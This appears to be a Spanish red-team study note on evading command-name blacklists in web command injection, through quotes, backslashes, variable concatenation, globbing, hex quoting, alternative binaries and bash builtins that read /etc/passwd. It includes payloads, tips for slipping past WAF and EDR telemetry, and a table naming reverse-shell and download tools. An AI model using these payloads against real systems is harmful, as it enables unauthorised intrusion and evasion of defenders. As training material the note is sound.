---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Command-Injection
Descripción: "Romper la coincidencia textual que busca una blacklist de comandos sin cambiar lo que la shell acaba ejecutando: comillas, backslash, variables y globbing"
Fecha de actualización: 2026-12-11
Nota previa: "[[05 - Bypass de caracteres en blacklist]]"
Nota siguiente: "[[07 - Ofuscación avanzada de comandos]]"
Area: "[[Command Injection.base|Command Injection]]"
---
Aun habiendo resuelto los caracteres, la petición puede seguir bloqueada: hay un filtro distinto que inspecciona el **nombre del comando**. Una blacklist de comandos es una lista de palabras (`whoami`, `cat`, `nc`, `bash`…), y la clave para evadirla es entender cómo compara: <mark style="background: #ADCCFFA6;">busca una coincidencia textual exacta</mark>. Si la shell ejecuta `whoami` pero el filtro no "ve" esa cadena literal, pasamos.

# Cómo compara el filtro

Un filtro de comandos típico en `PHP` recorre la entrada buscando cada palabra prohibida:

```php
$blacklist = ['whoami', 'cat', ...SNIP...];
foreach ($blacklist as $word) {
    if (strpos($_POST['ip'], $word) !== false) {
        echo "Invalid input";
    }
}
```

`strpos` busca la subcadena exacta `whoami`. <mark style="background: #8000E1A6;">Si rompemos esa secuencia de caracteres —sin cambiar lo que la shell acaba ejecutando— el `strpos` no encuentra nada y el comando corre igual</mark>. Todas las técnicas siguientes explotan la misma idea: insertar caracteres que la shell descarta durante el *parsing*, antes de resolver el nombre del binario.

# Caracteres que la shell ignora

## Comillas (Linux y Windows)

Lo más simple y portable: intercalar comillas simples o dobles entre los caracteres del comando. `bash` y `PowerShell` las eliminan al procesar la línea (*quote removal*) y ejecutan el comando intacto:

```shell-session
$ w'h'o'am'i
21y4d

$ w"h"o"am"i
21y4d
```

> [!warning]+ Dos reglas con las comillas
> <mark style="background: #FFB8EBA6;">No se pueden mezclar tipos</mark> (`w'h"o'ami` rompe) y <mark style="background: #FFB8EBA6;">el número de comillas debe ser par</mark> —cada apertura necesita su cierre—. Si el payload falla, cuenta las comillas antes de descartar la técnica.

## Backslash y `$@` (solo Linux)

`bash` también ignora la contrabarra `\` y el parámetro posicional `$@` insertados dentro de una palabra. A diferencia de las comillas, aquí <mark style="background: #FFB8EBA6;">el número no tiene por qué ser par</mark>: puede ir uno solo:

```bash
who$@ami
w\ho\am\i
```

## Caret `^` (solo Windows)

En `cmd.exe`, el caret es el carácter de escape y se ignora dentro de una palabra:

```cmd-session
C:\htb> who^ami
21y4d
```

# Por qué funciona (y por qué es robusto)

Merece entenderlo para no aplicarlo de memoria. `bash` procesa cada línea en una secuencia fija de fases: expansión de llaves, de tilde, de parámetros y variables, sustitución de comandos, expansión aritmética, *word splitting* y, casi al final, *quote removal* —la eliminación de las comillas y backslashes que hayan sobrevivido—. <mark style="background: #8000E1A6;">El nombre del comando se resuelve después de todo eso</mark>, sobre una cadena ya limpia de comillas. El filtro, en cambio, inspecciona la cadena **cruda** tal como entró por HTTP, antes de cualquier fase. Atacante y filtro miran representaciones distintas del mismo comando, y esa brecha entre lo que el filtro ve y lo que la shell ejecuta es justo lo que explotamos —y la razón de que la [[07 - Ofuscación avanzada de comandos|codificación de la nota siguiente]] sea tan efectiva: el texto que viaja no se parece en nada al comando final—. Es el mismo principio que sostiene la [[07 - Ofuscación avanzada de comandos|ofuscación avanzada]]: separar lo que el filtro ve de lo que la shell ejecuta.

# Resolver el binario sin nombrarlo

## Concatenación con variables

Trocear el comando en variables de shell y reensamblarlo. El filtro nunca ve la palabra completa:

```bash
a=who;b=ami;$a$b      # ejecuta whoami
```

## Wildcards / globbing

<mark style="background: #FF5582A6;">Se puede ejecutar un binario sin teclear su nombre</mark>, dejando que el *globbing* lo resuelva por su ruta. Útil cuando el propio nombre del binario está filtrado:

```bash
/???/c?t /etc/passwd      # /bin/cat /etc/passwd
/usr/bin/wh*              # ejecuta whoami si es el único match
```

Los comodines `?` (un carácter) y `*` (varios) hacen que la shell expanda la ruta al binario real, evitando por completo su nombre en la blacklist. Es una de las técnicas más potentes y menos catalogadas.

## Clases de caracteres: globbing preciso

El problema de `/???/c?t` es que `?` casa con **cualquier** carácter, así que la expansión puede resolver a un binario distinto del que querías —o a varios, y entonces `bash` pasa los sobrantes como argumentos y el comando falla—. Las clases de caracteres resuelven eso:

```shell-session
$ /bin/[c]at /etc/passwd
root:x:0:0:root:/root:/bin/bash
$ /bin/c[a]t /etc/passwd
root:x:0:0:root:/root:/bin/bash
```

<mark style="background: #FF5582A6;">`[c]` casa exactamente con `c` y nada más</mark>, así que la expansión es determinista: resuelve a `/bin/cat` y solo a `/bin/cat`. Para el filtro, la cadena `/bin/[c]at` no contiene la subcadena `cat`. Es la variante que conviene usar por defecto, porque no depende de que el *glob* sea único.

## Determinar la longitud de la ruta

Si vas a usar `?`, cada uno representa un carácter exacto y hay que acertar la longitud. `/???/c?t` funciona porque `/bin/` tiene tres letras. Cuando no sabes la ruta, se averigua por fuerza bruta con un oráculo booleano barato:

```shell-session
$ ls /???/whoami       ; echo $?      # /usr/ no, son 3 chars: no existe
2
$ ls /???/???/whoami   ; echo $?      # /usr/bin/whoami
0
```

En un objetivo ciego el `exit code` no se ve, pero sí el **tiempo** o la diferencia entre error y silencio. La alternativa que evita el problema del todo: <mark style="background: #FFB8EBA6;">`$(which whoami)` o `$(command -v whoami)`</mark>, que resuelven la ruta en ejecución. Y si la palabra `whoami` está filtrada, se combina con esta misma nota: `$(command -v w'h'oami)`.

## ANSI-C quoting en el nombre del comando

La cita `$'...'` no solo produce caracteres sueltos: también rompe el nombre del comando sin dejar comillas visibles para una firma de comillas intercaladas:

```shell-session
$ $'who'ami
21y4d
$ $'\x77\x68\x6f\x61\x6d\x69'
21y4d
```

La segunda forma es la interesante: <mark style="background: #8000E1A6;">el comando no aparece en ningún momento como texto en la petición</mark>, solo como hexadecimal, y no usa `base64` ni sub-shells —que es justo lo que vigilan las reglas de WAF y de EDR—.

# La estrategia que suele ser mejor: cambiar de binario

Antes de ofuscar `cat`, pregúntate si necesitas `cat`. <mark style="background: #FFB86CA6;">Una blacklist lista los comandos que su autor conoce</mark>, y la lista de binarios que leen un fichero es mucho más larga que la de cualquier blacklist:

| Objetivo | Binario habitual | Alternativas que casi nunca están en la lista |
| - | - | - |
| Leer un fichero | `cat` | `head`, `tail`, `more`, `less`, `nl`, `od`, `xxd`, `base64`, `sort`, `grep ''`, `tac`, `strings`, `awk '{print}'`, `sed ''` |
| Listar un directorio | `ls` | `echo *`, `find .`, `dir`, `printf '%s\n' *` |
| Resolver identidad | `whoami` | `id`, `echo $USER`, `cat /proc/self/status`, `logname` |
| Descargar | `curl`, `wget` | `/dev/tcp` de bash, `python3 -c`, `perl`, `nc`, `openssl s_client` |
| Shell inversa | `nc`, `bash -i` | `/dev/tcp/IP/PORT`, `socat`, `php -r`, `awk` |

<mark style="background: #FF5582A6;">`echo *` es el que más sorprende</mark>: lista el directorio actual sin invocar ningún binario externo, porque `echo` es un *builtin* y el `*` lo expande la propia shell. Lo mismo con `$USER` frente a `whoami`.

Esta tabla es la razón de ser de **GTFOBins**: no es un catálogo de evasión, es un catálogo de *qué binario inesperado hace la acción que quieres*. Consultarlo antes de ofuscar ahorra la mitad del trabajo, y el payload resultante es más limpio —y por tanto más silencioso en el SIEM— que un `base64` reconstruido.

## Lectura sin binario: los *builtins* de bash

Si el filtro bloquea todos los binarios externos, `bash` por sí solo lee ficheros:

```bash
while read -r l; do echo "$l"; done < /etc/passwd
printf '%s\n' "$(</etc/passwd)"
mapfile -t x < /etc/passwd; echo "${x[@]}"
```

`$(<fichero)` es la forma más corta y <mark style="background: #FFB8EBA6;">no invoca ningún proceso</mark>, lo que además significa que no deja un `execve` en la telemetría del EDR: no hay un `cat` que registrar.

| Técnica | Ejemplo | Plataforma | Nº par |
| - | - | - | - |
| Comillas | `w'h'o'am'i` | Linux + Windows | Sí |
| Backslash / `$@` | `w\ho\am\i`, `who$@ami` | Linux | No |
| Caret | `who^ami` | Windows | No |
| Variables | `a=who;b=ami;$a$b` | Linux | — |
| Wildcards | `/???/c?t /etc/passwd` | Linux | — |

# Realidad frente a un WAF

> [!warning]+ Lo más detectado del módulo
> Las comillas y backslashes intercalados son de los patrones que **mejor** detecta un WAF moderno —ven `w'h'o'am'i` y saltan—. Contra una blacklist casera de aplicación siguen funcionando de maravilla; contra `Cloudflare` o el `OWASP CRS`, recurre a wildcards, concatenación de variables o directamente a la [[07 - Ofuscación avanzada de comandos|ofuscación con codificación]] de la siguiente nota, que no deja una firma reconocible.

> [!info]+ Fuentes
> - [PayloadsAllTheThings — Bypass blacklisted commands](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-blacklisted-commands)
> - [GTFOBins](https://gtfobins.github.io/) — binarios alternativos para la misma acción cuando el habitual está vetado.

Estas inserciones cambian el aspecto del comando, pero un WAF las reconoce. El siguiente paso es la ofuscación que transforma el comando hasta hacerlo irreconocible: [[07 - Ofuscación avanzada de comandos]].
